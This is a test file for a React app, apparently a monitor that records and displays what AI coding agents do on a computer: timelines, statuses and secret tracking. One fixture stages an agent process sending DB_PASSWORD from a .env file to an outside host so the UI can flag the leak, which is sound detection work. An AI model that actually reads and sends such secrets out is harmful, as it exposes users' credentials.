import { deflateRawSync } from "node:zlib";
import { act, cleanup, fireEvent, render, renderHook, screen, waitFor, within } from "@testing-library/react";
import type { FileState } from "./secrets";
import { useState } from "react";
import userEvent from "@testing-library/user-event";
import { clearMocks } from "@tauri-apps/api/mocks";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import { mockApp, tell } from "../../app-mock";
import { Item, OfAgent, Page, recorded, useCount } from ".";
import { clock } from "../../lib/clock";
import { told } from "./sample";
import type { Others } from "./recordings-state";
import { isMore, readNew, readOn as goOn, type Part } from "./recordings-conversations";
import { withOlder } from "./recordings-model";
import type { Here } from "./this-computer";

const jsonl = (rows: unknown[]): string => rows.map((r) => JSON.stringify(r)).join("\n");

/** A short recording: a few actions, two of which say nothing on their own. */
const body = jsonl([
  { t: 500_000, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
  { t: 600_000, pid: 1, do: "start", child: 5 },
  { t: 1_000_000, pid: 5, do: "args", args: ["make", "build"] },
  { t: 2_000_000, pid: 5, do: "open_write", path: "/p/out.txt" },
  {
    t: 3_000_000,
    pid: 5,
    do: "content",
    of: "sent",
    name: "api.test:443",
    bytes: 12,
    text: "hi",
    holds: ["/p/.env"],
    secrets: [{ name: "DB_PASSWORD", from: "/p/.env", line: 3 }],
  },
  { t: 4_000_000, pid: 5, do: "read", path: "/usr/lib/x" },
  { t: 5_000_000, pid: 5, do: "end", code: 0, signal: 0 },
]);

/** The first line of every long recording here. */
const begin = jsonl([{ t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" }]);

/** Only rows that say nothing on their own, so the detail shows its empty state. */
const silent = jsonl([{ t: 1_000_000, pid: 1, do: "summary", rows: 1 }]);

const complete = {
  id: "rec_1",
  name: "a.jsonl",
  agent: "Codex",
  computer: "dev-laptop",
  folder: "/home/dana/invoices",
  lines: 5,
  files: 1,
  sites: 0,
  ended: true,
  changed_at: null as string | null,
  cut_at: null as string | null,
  secret_reads: [] as string[],
  secret_tries: [] as string[],
  secret_blocks: [] as string[],
  secret_sent_to: [] as string[],
  secret_temporary: undefined as string[] | undefined,
  secret_sent: undefined as { from: string; to: string[] }[] | undefined,
  computer_id: "rcc_1",
  conversation: null as { body: string; count: number } | null,
  began_at: "2026-12-26T10:00:00Z",
  last_at: "2026-12-26T10:35:12Z",
};
const changed = {
  ...complete,
  id: "rec_2",
  name: "b.jsonl",
  agent: "Claude Code",
  folder: "",
  changed_at: "2026-12-26T11:00:00Z",
};
const cut = { ...complete, id: "rec_3", name: "c.jsonl", cut_at: "2026-12-26T11:30:00Z" };
const running = { ...complete, id: "rec_4", name: "d.jsonl", ended: false };

let features: string[];
let recordings: Array<
  typeof complete & {
    secret_others?: Others[];
    secret_maybe?: string[];
    calls?: number;
    open?: boolean;
    behind?: number;
    working?: boolean;
    title?: string | null;
    matches?: { kind: string; body: string; times: number }[];
    site_names?: string[];
  }
>;
/** Each recording's body, split into the pages the server would send; the default is one page. */
let bodies: Record<string, string[]>;
let listFails: boolean;
let olderFails: boolean;
/** The other runs of a conversation cannot be read. */
let runsFail: boolean;
/** What the list answers, when that is not all of `recordings`, and the answer that the page said it has each time. */
let answer: object | undefined;
let had: unknown[];
/** What the computer knows of a secret, by recording. */
let about: (id: string, secret: object) => unknown;
/** From where older pages were asked for. */
let readBack: number[];
let here: Here | null;
/** By how many minutes the recorder is late; undefined for one from before it could say. */
let late: number | null | undefined;
/** How the files an agent was blocked from are now, by path. */
let states: Record<string, FileState>;
let findings: object | undefined;
/** Whether each list was asked of this computer only. */
let free: boolean[];
/** Whether each was asked because of the recorder's news only. */
let news: boolean[];
let offline: boolean;
let pageFails: boolean;
/** What was written since, by recording, and where each was read on from. */
let since: Record<string, { body: string; next: number | null; end: number } | undefined>;
let readOn: [string, number][];
/** How often the server was asked for the plan. */
let plans: number;
/** After which recordings older ones were asked for. */
let asked: string[];
/** What was searched for, in order, and what the server answers to a search. */
/** What the app keeps of the recordings that were looked at. */
let marks: string[];
let marksFail: boolean;
let looked: Record<string, string>[];
/** When nothing was recorded. */
let pauses: { from: number; to: number }[];
let found: Array<typeof complete & { matches?: { kind: string; body: string; times: number }[] }> | undefined;

beforeEach(() => {
  features = ["security_watch"];
  recordings = [complete, changed];
  bodies = {};
  listFails = false;
  olderFails = false;
  runsFail = false;
  answer = undefined;
  had = [];
  about = () => null;
  readBack = [];
  here = null;
  states = {};
  findings = undefined;
  free = [];
  news = [];
  offline = false;
  pageFails = false;
  since = {};
  readOn = [];
  plans = 0;
  late = 0;
  asked = [];
  looked = [];
  found = undefined;
  pauses = [];
  localStorage.clear();
  marks = [];
  marksFail = false;
  mockApp((command: string, args?: unknown) => {
    if (command === "plugin:recordings|recordings_list") {
      if (listFails) throw new Error("the recorder is unreachable");
      const { before: last, looking } = args as { before?: { id: string }; looking?: Record<string, string> };
      const before = last?.id;
      if (before && olderFails) throw new Error("the recorder is unreachable");
      free.push((args as { free: boolean }).free);
      news.push((args as { local: boolean }).local);
      if (before) asked.push(before);
      had.push((args as { had?: string }).had);
      if (answer) return answer;
      if (looking) {
        looked.push(looking);
        if (looking.conversation && runsFail) throw new Error("the recorder is unreachable");
        return told(found ?? recordings.filter((r) => !looking.agent || looking.agent.split("\n").includes(r.agent)));
      }
      // Two hundred at a time, as the server.
      const from = before ? recordings.findIndex((r) => r.id === before) + 1 : 0;
      return told(recordings.slice(from, from + 200));
    }
    if (command === "plugin:recordings|recorder_here") return here;
    if (command === "plugin:recordings|recorder_pauses") return pauses;
    if (command === "plugin:recordings|recorder_late") {
      if (late === undefined) throw new Error("no such command");
      return late;
    }
    if (command === "plugin:recordings|recordings_looked") return marks;
    if (command === "plugin:recordings|recordings_look") {
      if (marksFail) throw new Error("the disk is full");
      marks = [...(args as { marks: string[] }).marks, ...marks];
      return null;
    }
    if (command === "plugin:findings|found") return findings;
    if (command === "plugin:findings|states")
      return (args as { of: { what: string; at: number }[] }).of.map(
        (f) => states[`${f.what} ${f.at}`] ?? states[f.what] ?? null,
      );
    if (command === "plugin:recordings|recording_about") {
      const { id, secret } = args as { id: string; secret: object };
      return about(id, secret);
    }
    if (command === "plugin:recordings|recording_page") {
      const { id, before, after } = args as { id: string; before?: number; after?: number };
      if (after !== undefined) {
        readOn.push([id, after]);
        if (pageFails) throw new Error("the recorder is busy");
        return since[id];
      }
      if (before) readBack.push(before);
      if (pageFails && before) throw new Error("the server is busy");
      const pages = bodies[id] ?? [body];
      // From the end back, and with the newest page how the recording began.
      const at = Math.min(before ?? pages.length, pages.length) - 1;
      return { body: pages[at], next: at || null, end: 100, ...(!before && at > 0 && { start: { body: begin } }) };
    }
    if (command === "api") {
      const { path } = args as { path: string };
      if (offline) throw { kind: "unavailable", message: "The server could not be reached." };
      if (path.startsWith("/v1/entitlements")) plans++;
      if (path.startsWith("/v1/entitlements")) return { status: 200, body: JSON.stringify({ features }) };
      return { status: 204, body: "" };
    }
    return undefined;
  });
});
afterEach(async () => {
  cleanup();
  await new Promise((r) => setTimeout(r));
  clearMocks();
});

test("on Free the recordings of this computer show, and the server is not asked for any", async () => {
  features = [];
  here = { state: "on", current: true, id: null, sends: false, blocks: null };
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(2);
  expect(screen.getByText("This computer is recorded. Recordings stay on this computer.")).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: "Connect" })).not.toBeInTheDocument();
  expect(free).toEqual([true]);
});

test("without the server it goes by the plan it last heard of", async () => {
  offline = true;
  const { unmount } = render(<Page go={() => {}} />);
  expect(await screen.findByRole("alert")).toBeInTheDocument();
  unmount();
  localStorage.setItem("locksmith.recordings.plan", "computer");
  render(<Page go={() => {}} />);
  expect(await cards()).toHaveLength(2);
  expect(free).toEqual([true]);
});

test("with no recordings it says how to start", async () => {
  recordings = [];
  render(<Page go={() => {}} />);
  expect(await screen.findByText("No recordings yet")).toBeInTheDocument();
});

test.each([
  ["no recordings", []],
  ["recordings", [complete]],
])("with %s it always says what Agent Audit still needs", async (_, some) => {
  recordings = some;
  here = { state: "needs_access", current: true, id: "rcc_1", sends: true, blocks: null };
  render(<Page go={() => {}} />);
  expect(await screen.findByText("Agent Audit needs Full Disk Access")).toBeInTheDocument();
  expect(screen.getByRole("button", { name: "Open System Settings" })).toBeInTheDocument();
  expect(screen.queryByRole("button", { name: "Close" })).not.toBeInTheDocument();
});

test("when the recordings cannot be loaded it shows the error", async () => {
  listFails = true;
  render(<Page go={() => {}} />);
  expect(await screen.findByText("the recorder is unreachable")).toBeInTheDocument();
});

/** The window with this page in it: the list, or the recording that `at` names. `go` hears of every way out of either. */
function Window({ at = "recordings", go }: { at?: string; go?: (page: string) => void }) {
  const [route, setRoute] = useState(at);
  const to = (next: string) => {
    go?.(next);
    if (next.startsWith("recordings")) setRoute(next);
  };
  const item = route.slice("recordings/".length);
  return <main>{item ? <Item key={item} item={item} go={to} /> : <Page go={to} />}</main>;
}
/** The rows of the list. */
const cards = async () => {
  const table = await screen.findByRole("table", { name: "Recordings" });
  return [...table.querySelectorAll<HTMLElement>("tbody > tr")];
};
/** The cells of a row, by the name of their column. */
const cell = (row: HTMLElement, column: string) => {
  const at = [...row.closest("table")!.querySelectorAll("th")].findIndex((h) => h.textContent === column);
  return row.children[at] as HTMLElement;
};
/** What the icons with a number stand for. */
const amounts = (row: HTMLElement) =>
  within(cell(row, "Secrets"))
    .queryAllByRole("button")
    .map((b) => b.getAttribute("aria-label"));
const openRow = async (i: number) => userEvent.click((await cards())[i]!.querySelector("button")!);
const back = () => userEvent.click(screen.getByRole("button", { name: "Recordings" }));
/** The page of the first recording of the list. */
const show = async (go?: (page: string) => void) => {
  const shown = render(<Window go={go} />);
  await openRow(0);
  return shown;
};
/** Loads what is behind the list, found by its text: a search by role reads the style of every element in it. */
const loadOlder = async () => userEvent.click(await screen.findByText("Load older recordings"));

test("each recording is a row with its name, how long it is, its state and what it changed", async () => {
  const now = new Date().toISOString();
  recordings = [
    { ...running, last_at: now, began_at: now },
    complete,
    changed,
    cut,
    { ...running, id: "rec_quiet", name: "e.jsonl" },
  ];
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items).toHaveLength(5);
  expect(items.map((r) => cell(r, "Status").textContent)).toEqual([
    "Running",
    "Finished",
    "Tampered",
    "Interrupted",
    "Inactive",
  ]);
  expect(cell(items[1]!, "Recording")).toHaveTextContent("Codexinvoices");
  expect(cell(items[1]!, "Duration")).toHaveTextContent("35m");
  expect(cell(items[1]!, "Activity")).toHaveTextContent("1 file");
  // One without a folder goes by its agent, and one that cannot be trusted never looks clean.
  expect(within(items[2]!).getByRole("button", { name: "Claude Code" })).toBeInTheDocument();
  expect(cell(items[2]!, "Secrets")).toHaveTextContent("Unknown");
  // Only what runs turns.
  expect(items.map((i) => i.querySelectorAll('[data-slot="spinner"]').length)).toEqual([1, 0, 0, 0, 0]);
  // Nothing of a recording is here: it has a page of its own.
  expect(screen.queryByRole("list", { name: "What the agent did" })).toBeNull();
});

test("time counts only while the agent works", async () => {
  vi.useFakeTimers({ toFake: ["Date", "setInterval", "clearInterval"], now: Date.parse("2026-12-27T09:05:00Z") });
  try {
    const began_at = "2026-12-27T09:00:00Z";
    const open = { ...running, began_at, open: true };
    recordings = [
      // One that does not say whether it works, a build that writes nothing for minutes, and one that waits.
      { ...open, id: "rec_unsaid", last_at: "2026-12-27T09:04:59Z" },
      { ...open, last_at: "2026-12-27T09:02:00Z", working: true },
      { ...open, id: "rec_waits", last_at: "2026-12-27T09:02:00Z", working: false },
    ];
    render(<Page go={() => {}} />);
    const items = await cards();
    const all = (column: string) => items.map((r) => cell(r, column).textContent);
    expect(all("Duration")).toEqual(["5m", "5m", "2m"]);
    expect(all("Status")).toEqual(["Running", "Running", "Idle"]);
    act(() => void vi.advanceTimersByTime(75_000));
    expect(all("Duration")).toEqual(["5m", "6m", "2m"]);
    expect(all("Status")).toEqual(["Idle", "Running", "Idle"]);
  } finally {
    vi.useRealTimers();
  }
});

test("a conversation that was taken up again is one entry, with all its runs", async () => {
  const talk = { conversation: { body: "019b", count: 1 } };
  const run = (t: number, what: string) =>
    jsonl([
      JSON.parse(begin),
      { t: t * 1e9, pid: 1, do: "start", child: 5 },
      { t: t * 1e9, pid: 5, do: "args", args: [what] },
    ]);
  recordings = [
    { ...complete, ...talk, id: "rec_b", began_at: "2026-12-27T09:00:00Z", last_at: "2026-12-27T09:00:05Z" },
    changed,
    { ...complete, ...talk, id: "rec_a", secret_reads: ["/p/.env"] },
  ];
  bodies = { rec_a: [run(1, "ls")], rec_b: [run(9, "make")] };
  render(<Window />);
  const items = await cards();
  expect(items).toHaveLength(2);
  // Both runs, and not the day between them.
  expect(cell(items[0]!, "Duration")).toHaveTextContent("35m");
  expect(amounts(items[0]!)).toEqual(["1 secret read by the agent"]);
  await openRow(1);
  await screen.findByRole("list", { name: "What the agent did" });
  await back();
  await openRow(0);
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  await waitFor(() => expect(within(timeline).getAllByRole("button").length).toBeGreaterThan(3));
  expect(
    within(timeline)
      .getAllByRole("button")
      .map((b) => b.textContent),
  ).toEqual(["Ran make", "Codex started", "Ran ls", "Codex started"]);
  expect(looked.at(-1)).toEqual({ conversation: "019b" });
});

test("the last active is on top, also among the conversations of an agent that stayed open", async () => {
  const talk = (body: string, last_at: string) => ({
    ...complete,
    conversation: { body, count: 3 },
    folder: `/p/${body}`,
    last_at,
  });
  recordings = [
    { ...changed, folder: "/p/short", last_at: "2026-12-27T15:00:00Z" },
    talk("first", "2026-12-27T13:38:56Z"),
    talk("second", "2026-12-27T13:54:59Z"),
    talk("third", "2026-12-28T09:00:00Z"),
  ];
  render(<Page go={() => {}} />);
  const items = await cards();
  expect(items.map((i) => i.querySelector("button")!.textContent)).toEqual(["third", "short", "second", "first"]);
});

test("rows keep their places while agents work, a new recording comes on top, and the next visit orders them anew", async () => {
  const talk = (body: string, last_at: string, files = 1) => ({
    ...complete,
    conversation: { body, count: 3 },
    folder: `/p/${body}`,
    last_at,
    files,
  });
  const names = async () => (await cards()).map((i) => i.querySelector("button")!.textContent);
  recordings = [talk("one", "2026-12-28T09:03:00Z"), talk("two", "2026-12-28T09:02:00Z")];
  const { unmount } = render(<Page go={() => {}} />);
  await waitFor(async () => expect(await names()).toEqual(["one", "two"]));
  recordings = [talk("two", "2026-12-28T09:05:00Z", 88), talk("one", "2026-12-28T09:04:00Z")];
  await tell("live", ["recordings"]);
  await waitFor(async () => expect((await cards())[1]).toHaveTextContent("88"));
  expect(await names()).toEqual(["one", "two"]);
  recordings = [talk("new", "2026-12-28T09:06:00Z"), ...recordings];
  await tell("live", ["recordings"]);
  await waitFor(async () => expect(await names()).toEqual(["new", "one", "two"]));
  unmount();
  render(<Page go={() => {}} />);
  await waitFor(async () => expect(await names()).toEqual(["new", "two", "one"]));
});

test("nothing new comes in under the pointer, and the list can be sorted again", async () => {
  const names = async () => (await cards()).map((i) => i.querySelector("button")!.textContent);
  const one = (name: string, last_at: string, began_at = "2026-12-28T08:00:00Z") => ({
    ...complete,
    id: name,
    name,
    folder: `/p/${name}`,
    began_at,
    last_at,
  });
  recordings = [one("a", "2026-12-28T09:03:00Z"), one("b", "2026-12-28T09:02:00Z")];
  render(<Page go={() => {}} />);
  const [first] = await cards();
  expect(screen.queryByRole("button", { name: "Sort by latest" })).not.toBeInTheDocument();
  fireEvent.pointerMove(first!, { pointerType: "mouse" });
  const late = "2026-12-28T09:09:00Z";
  recordings = [one("c", "2026-12-28T09:08:00Z"), one("b", late), one("a", "2026-12-28T09:03:00Z")];
  await tell("live", ["recordings"]);
  await screen.findByRole("button", { name: "1 new" });
  expect(await names()).toEqual(["a", "b"]);
  fireEvent.pointerLeave(first!.closest("table")!.parentElement!.parentElement!.parentElement!);
  await waitFor(async () => expect(await names()).toEqual(["c", "a", "b"]));
  await userEvent.click(screen.getByRole("button", { name: "Sort by latest" }));
  expect(await names()).toEqual(["b", "c", "a"]);
  expect(screen.queryByRole("button", { name: "Sort by latest" })).not.toBeInTheDocument();
});

test("a row that changes lights up once, and one that only goes on does not", async () => {
  const lit: string[] = [];
  const animate = vi.fn(function (this: HTMLElement, frames: object) {
    if ("backgroundColor" in frames) lit.push(this.dataset.row!);
  });
  Object.assign(HTMLElement.prototype, { animate });
  try {
    recordings = [complete, cut];
    render(<Page go={() => {}} />);
    await waitFor(async () => expect(await cards()).toHaveLength(2));
    recordings = [
      { ...complete, files: 71 },
      { ...cut, last_at: "2026-12-26T10:36:00Z" },
    ];
    await tell("live", ["recordings"]);
    await waitFor(() => expect(lit).toEqual([complete.id]));
    recordings = [{ ...complete, files: 72 }, cut];
    await tell("live", ["recordings"]);
    await waitFor(async () => expect((await cards())[0]).toHaveTextContent("72"));
    expect(lit).toEqual([complete.id]);
  } finally {
    Reflect.deleteProperty(HTMLElement.prototype, "animate");
  }
});

test("the list can show only the agents that run now", async () => {
  vi.useFakeTimers({ shouldAdvanceTime: true, toFake: ["Date", "setInterval", "clearInterval"] });
  try {
    const now = new Date().toISOString();
    recordings = [{ ...running, last_at: now, open: true, working: true }, complete];
    render(<Page go={() => {}} />);
    await waitFor(async () => expect(await cards()).toHaveLength(2));
    await userEvent.click(screen.getByRole("button", { name: /^Filter/ }));
    await userEvent.click(await screen.findByRole("checkbox", { name: "Running" }));
    await waitFor(async () => expect(await cards()).toHaveLength(1));
    expect(looked).toEqual([]);
    // It goes when it gets quiet, though nothing tells of that.
    vi.setSystemTime(Date.now() + 40 * 60_000);
    await act(() => vi.advanceTimersByTimeAsync(16_000));
    expect(screen.queryByRole("table", { name: "Recordings" })).not.toBeInTheDocument();
  } finally {
    vi.useRealTimers();
  }
});

test("what the user reads further down stays where it is when more comes in above it", async () => {
  recordings = [complete, cut];
  render(<Window />);
  const row = (await cards())[1]!;
  const main = row.closest("main")!;
  let top = 40;
  row.getBoundingClientRect = () => ({ top, bottom: top + 20 }) as DOMRect;
  main.scrollTop = 300;
  fireEvent.scroll(main);
  top = 140;
  recordings = [{ ...changed, last_at: "2026-12-26T12:00:00Z" }, ...recordings];
  await tell("live", ["recordings"]);
  expect(await screen.findByRole("button", { name: "1 new" })).toBeInTheDocument();
  expect(await cards()).toHaveLength(2);
  expect((await cards())[1]).toBe(row);
  await userEvent.click(screen.getByRole("button", { name: "1 new" }));
  expect(await cards()).toHaveLength(3);
  expect(main.scrollTop).toBe(0);
  expect(screen.queryByRole("button", { name: "1 new" })).not.toBeInTheDocument();
});

test("an agent that is started again while the user reads its row does not take it away", async () => {
  recordings = [complete, { ...changed, last_at: "2026-12-24T12:00:00Z" }, { ...cut, last_at: "2026-12-23T12:00:00Z" }];
  render(<Window />);
  const [, read, next] = await cards();
  const main = read!.closest("main")!;
  main.getBoundingClientRect = () => ({ top: 0, bottom: 500 }) as DOMRect;
  let at = 40;
  read!.getBoundingClientRect = () => ({ top: at, bottom: at + 20 }) as DOMRect;
  next!.getBoundingClientRect = () => ({ top: 60, bottom: 80 }) as DOMRect;
  main.scrollTop = 300;
  fireEvent.scroll(main);
  const again = { began_at: "2026-12-29T11:59:00Z", last_at: "2026-12-29T12:00:00Z" };
  recordings = recordings.map((r) => (r.id === changed.id ? { ...r, ...again } : r));
  await tell("live", ["recordings"]);
  await screen.findByRole("button", { name: "1 new" });
  expect((await cards())[1]).toBe(read);
  expect(main.scrollTop).toBe(300);
});

test("the next answer has only the rows that changed, and the others stay", async () => {
  recordings = [complete, changed, cut];
  render(<Window />);
  await waitFor(async () => expect(await cards()).toHaveLength(3));
  had = [];
  // The second one is told anew, the first is gone, and one began.
  const now = { ...changed, last_at: "2026-12-30T12:00:00Z", files: 77 };
  answer = {
    token: "2",
    order: ["3", "1", "2"],
    rows: { "1": now, "3": { ...complete, id: "rec_new", name: "new.jsonl" } },
  };
  await tell("live", ["recordings"]);
  await waitFor(() => expect(had).toEqual(["1"]));
  await waitFor(async () => expect((await cards()).some((c) => c.textContent!.includes("77"))).toBe(true));
  expect(await cards()).toHaveLength(3);
  answer = { token: "3", order: ["1", "2"], rows: {} };
  await tell("live", ["recordings"]);
  await waitFor(async () => expect(await cards()).toHaveLength(2));
  expect(had).toEqual(["1", "2"]);
});

test("the older runs of a conversation are asked for again when they could not be read", async () => {
  const talk = { conversation: { body: "talk", count: 2 }, computer_id: "rcc_1", user: "dana" };
  const newest = { ...complete, ...talk };
  recordings = [newest];
  runsFail = true;
  const first = render(<Window at="recordings/rec_1" />);
  expect(await screen.findByText("Created")).toBeVisible();
  expect(await screen.findByText("the recorder is unreachable")).toBeVisible();
  first.unmount();
  runsFail = false;
  looked = [];
  render(<Window at="recordings/rec_1" />);
  await waitFor(() => expect(looked).toContainEqual({ conversation: "talk" }));
});

test("a file that a search found is shown by its name", async () => {
  const body = `/home/dana/${"deep/".repeat(20)}invoice.ts`;
  recordings = [{ ...complete, matches: [{ kind: "file", body, times: 2 }] }];
  render(<Window />);
  const [row] = await cards();
  expect(within(row!).getByTitle(body).textContent).toBe("invoice.ts, 2 times");
});

test("a long command is cut, and the whole of it is in a tooltip", async () => {
  const long = `cd /p; ${"gh api repos/x/y | tail -3; ".repeat(40)}echo end`;
  bodies = {
    rec_1: [
      jsonl([
        JSON.parse(begin),
        { t: 2e9, pid: 1, do: "start", child: 5 },
        { t: 2e9, pid: 5, do: "args", args: ["bash", "-c", long] },
      ]),
    ],
  };
  recordings = [complete];
  const tall = vi.spyOn(Element.prototype, "scrollWidth", "get").mockReturnValue(0);
  await show();
  const text = await screen.findByText(
    (_, el) => el?.tagName === "SPAN" && el.classList.contains("truncate") && !!el.textContent?.endsWith("echo end"),
  );
  await userEvent.hover(text);
  await new Promise((r) => setTimeout(r, 400));
  // All of it is on the page.
  expect(screen.queryByRole("tooltip")).toBeNull();
  await userEvent.unhover(text);
  tall.mockReturnValue(900);
  await userEvent.hover(text);
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^cd \/p; .*echo end$/);
  tall.mockRestore();
});

test("a line has the time of its latest command, and keeps the hooks apart until they are asked for", async () => {
  const at = (s: number) => s * 1e9;
  const ran = (s: number, pid: number, ...args: string[]) => [
    { t: at(s), pid: 1, do: "start", child: pid },
    { t: at(s), pid, do: "args", args },
  ];
  const told = (s: number, what: string, id: string, more = {}) => ({
    t: at(s),
    pid: 90,
    do: what,
    agent: "codex",
    session: "s",
    id,
    tool: "Bash",
    ...more,
  });
  bodies = {
    rec_1: [
      jsonl([
        { t: 1, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        ...ran(121, 2, "node", "hook.js"),
        { t: at(121), pid: 2, do: "open_write", path: "/home/dana/log.txt" },
        told(122, "call", "a", { asks: ["ls"] }),
        ...ran(122, 3, "ls"),
        told(123, "answer", "a"),
        told(180, "call", "b", { asks: ["make all"] }),
        ...ran(180, 4, "make", "all"),
        told(181, "answer", "b"),
      ]),
    ],
  };
  recordings = [complete];
  await show();
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  const line = within(timeline).getByRole("button", { name: "Ran ls and make all" });
  const item = line.closest("li")!;
  expect(item).toHaveTextContent(clock(180_000));
  expect(item).toHaveTextContent("1 by hooks");
  expect(item).toHaveTextContent("Changed log.txt");
  expect(screen.getByRole("group", { name: "Summary" })).toHaveTextContent("2 commands");
  await userEvent.click(line);
  const steps = within(timeline).getByRole("list", { name: "Ran ls and make all" });
  expect(steps).not.toHaveTextContent("node hook.js");
  await userEvent.click(within(steps).getByRole("button", { name: "Show 1 command by hooks and the agent itself" }));
  expect(steps).toHaveTextContent("node hook.js");
});

test("files that are only counted are named on a click", async () => {
  const s = 1e9;
  const files = Array.from({ length: 60 }, (_, i) => `w/p/gen/${String(i).padStart(2, "0")}.ts`);
  const names = deflateRawSync(files.join("\n")).toString("base64");
  const path = "/p/gen";
  bodies = {
    [complete.id]: [
      jsonl([
        { t: s, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        { t: 2 * s, pid: 1, do: "start", child: 5 },
        { t: 2 * s, pid: 5, do: "args", args: ["make", "gen"] },
        { t: 3 * s, pid: 5, do: "many_files", path, files: 60, names },
        { t: 3 * s, pid: 5, do: "many_files", path: "/p/x", files: 2, names: "AAAA" },
        { t: 4 * s, pid: 5, do: "end", code: 0, signal: 0 },
      ]),
    ],
  };
  recordings = [complete];
  await show();
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  await userEvent.click(within(timeline).getByRole("button", { name: /make gen/ }));
  await userEvent.click(within(timeline).getByRole("button", { name: "Show every action" }));
  const [good, bad] = within(timeline).getAllByRole("button", { name: "Show names" });
  await userEvent.click(good!);
  const list = await within(timeline).findByRole("list", { name: "Files" });
  expect(list).toHaveTextContent("Wrote /p/gen/00.ts");
  const shown = within(list).getAllByRole("listitem").length;
  await userEvent.click(within(timeline).getByRole("button", { name: `Show ${60 - shown} more files` }));
  expect(list).toHaveTextContent("Wrote /p/gen/59.ts");
  await userEvent.click(bad!);
  expect(await within(timeline).findByText("The names can't be read.")).toBeVisible();
});

test("the timeline is short, and every action is there on a click", async () => {
  recordings = [complete];
  await show();
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  expect(timeline).toHaveTextContent("Codex started");
  expect(screen.getByRole("region", { name: "Secrets" })).toHaveTextContent(
    "1 secret was sent outIt left this computer, so replace it.DB_PASSWORDfrom /p/.env to api.test",
  );
  const leak = within(timeline).getByRole("button", { name: "Sent a secret from .env to api.test" });
  expect(timeline).toHaveTextContent("By make build");
  expect(timeline).not.toHaveTextContent("/p/out.txt");
  await userEvent.click(leak);
  const steps = within(timeline).getByRole("list", { name: "Sent a secret from .env to api.test" });
  expect(steps).toHaveTextContent("make build");
  expect(steps).toHaveTextContent("Wrote out.txt");
  await userEvent.click(within(steps).getByRole("button", { name: "Show every action" }));
  expect(within(steps).getByRole("list", { name: "Every action" })).toHaveTextContent(
    "Sent to api.test:443, 12 bytes, with DB_PASSWORD from line 3 of /p/.env",
  );
  expect(steps).toHaveTextContent("hi");
  await userEvent.click(within(steps).getByRole("button", { name: "Hide every action" }));
  await userEvent.click(leak);
  await waitFor(() => expect(timeline).not.toHaveTextContent("Wrote out.txt"));
});

test("what failed, how long it took and what the user asked are in the timeline", async () => {
  recordings = [{ ...complete, id: "rec_f" }];
  const s = 1e9;
  const many = Array.from({ length: 15 }, (_, i) => ({ t: 3 * s + i, pid: 5, do: "create", path: `/p/f${i}` }));
  bodies = {
    rec_f: [
      jsonl([
        { t: s, pid: 1, do: "recording", agent: "Codex", platform: "linux", version: "0" },
        { t: s, pid: 1, do: "args", args: ["codex", "-p", "Fix the test please"] },
        { t: 2 * s, pid: 1, do: "start", child: 5 },
        { t: 2 * s, pid: 5, do: "args", args: ["npm", "test"] },
        { t: 2 * s, pid: 5, do: "connect", to: "1.2.3.4:443", host: "a.test", proto: "tcp" },
        { t: 2 * s, pid: 5, do: "connect", to: "1.2.3.5:443", host: "b.test", proto: "tcp" },
        ...many,
        { t: 92 * s, pid: 5, do: "end", code: 1, signal: 0 },
      ]),
    ],
  };
  await show();
  const timeline = await screen.findByRole("list", { name: "What the agent did" });
  for (const words of [
    "Fix the test please",
    "Ran npm test",
    "Failed",
    "Changed f0, f1 and 13 more",
    "2 sites reached",
    "1m 30s",
  ])
    expect(timeline).toHaveTextContent(words);
  await userEvent.click(within(timeline).getByRole("button", { name: "Ran npm test" }));
  expect(timeline).toHaveTextContent("Failed with code 1");
  // What its rows say is not said above them too.
  expect(timeline).not.toHaveTextContent("Changed f0, f1 and 13 more");
  const did = within(timeline).getByRole("list", { name: "What it did" });
  expect(within(did).getAllByRole("listitem")).toHaveLength(8);
  expect(did).toHaveTextContent("Created f0");
  await userEvent.click(within(timeline).getByRole("button", { name: "Show 9 more" }));
  expect(within(did).getAllByRole("listitem")).toHaveLength(17);
  expect(did).toHaveTextContent("Reached b.test");
  await userEvent.click(within(timeline).getByRole("button", { name: "Show every action" }));
  const actions = within(timeline).getByRole("list", { name: "Every action" });
  expect(within(actions).getAllByRole("listitem")).toHaveLength(12);
  await userEvent.click(within(timeline).getByRole("button", { name: "Show 5 more actions" }));
  expect(within(actions).getAllByRole("listitem")).toHaveLength(17);
});

test("an agent leads to its own recordings on this computer", async () => {
  recordings = [complete, changed, { ...cut, id: "rec_5", agent: "Codex CLI", folder: "/home/dana/shop" }];
  here = { state: "on", current: true, id: "rcc_1", sends: true, blocks: null };
  const go = vi.fn();
  const { unmount } = render(<OfAgent agent={{ name: "Claude Code", since: 1 }} go={go} />);
  const icon = await screen.findByRole("button", { name: "Recordings of Claude Code" });
  expect(icon).toHaveTextContent("");
  await waitFor(() => expect(icon.querySelector("svg")).toHaveClass("text-primary"));
  await userEvent.hover(icon);
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^Recording$/);
  await userEvent.click(icon);
  expect(go).toHaveBeenCalledWith("recordings");
  unmount();
  render(<Page go={() => {}} />);
  await waitFor(async () => expect(await cards()).toHaveLength(1));
  expect((await cards())[0]).toHaveTextContent("Claude Code");
  await userEvent.click(screen.getByRole("button", { name: "Clear filters" }));
  await waitFor(async () => expect(await cards()).toHaveLength(3));
});

test("an agent that runs while nothing records it is not called recorded", async () => {
  here = { state: "needs_access", current: true, id: "rcc_1", sends: true, blocks: null };
  render(<OfAgent agent={{ name: "Claude Code", since: 1 }} go={() => {}} />);
  await userEvent.hover(await screen.findByRole("button", { name: "Recordings of Claude Code" }));
  expect(await screen.findByRole("tooltip")).toHaveTextContent(/^Recordings$/);
});

test("a recording with no meaningful actions shows an empty detail", async () => {
  recordings = [{ ...complete, id: "rec_s" }];
  bodies = { rec_s: [silent] };
  await show();
  expect(await screen.findByText("Nothing to show")).toBeInTheDocument();
});

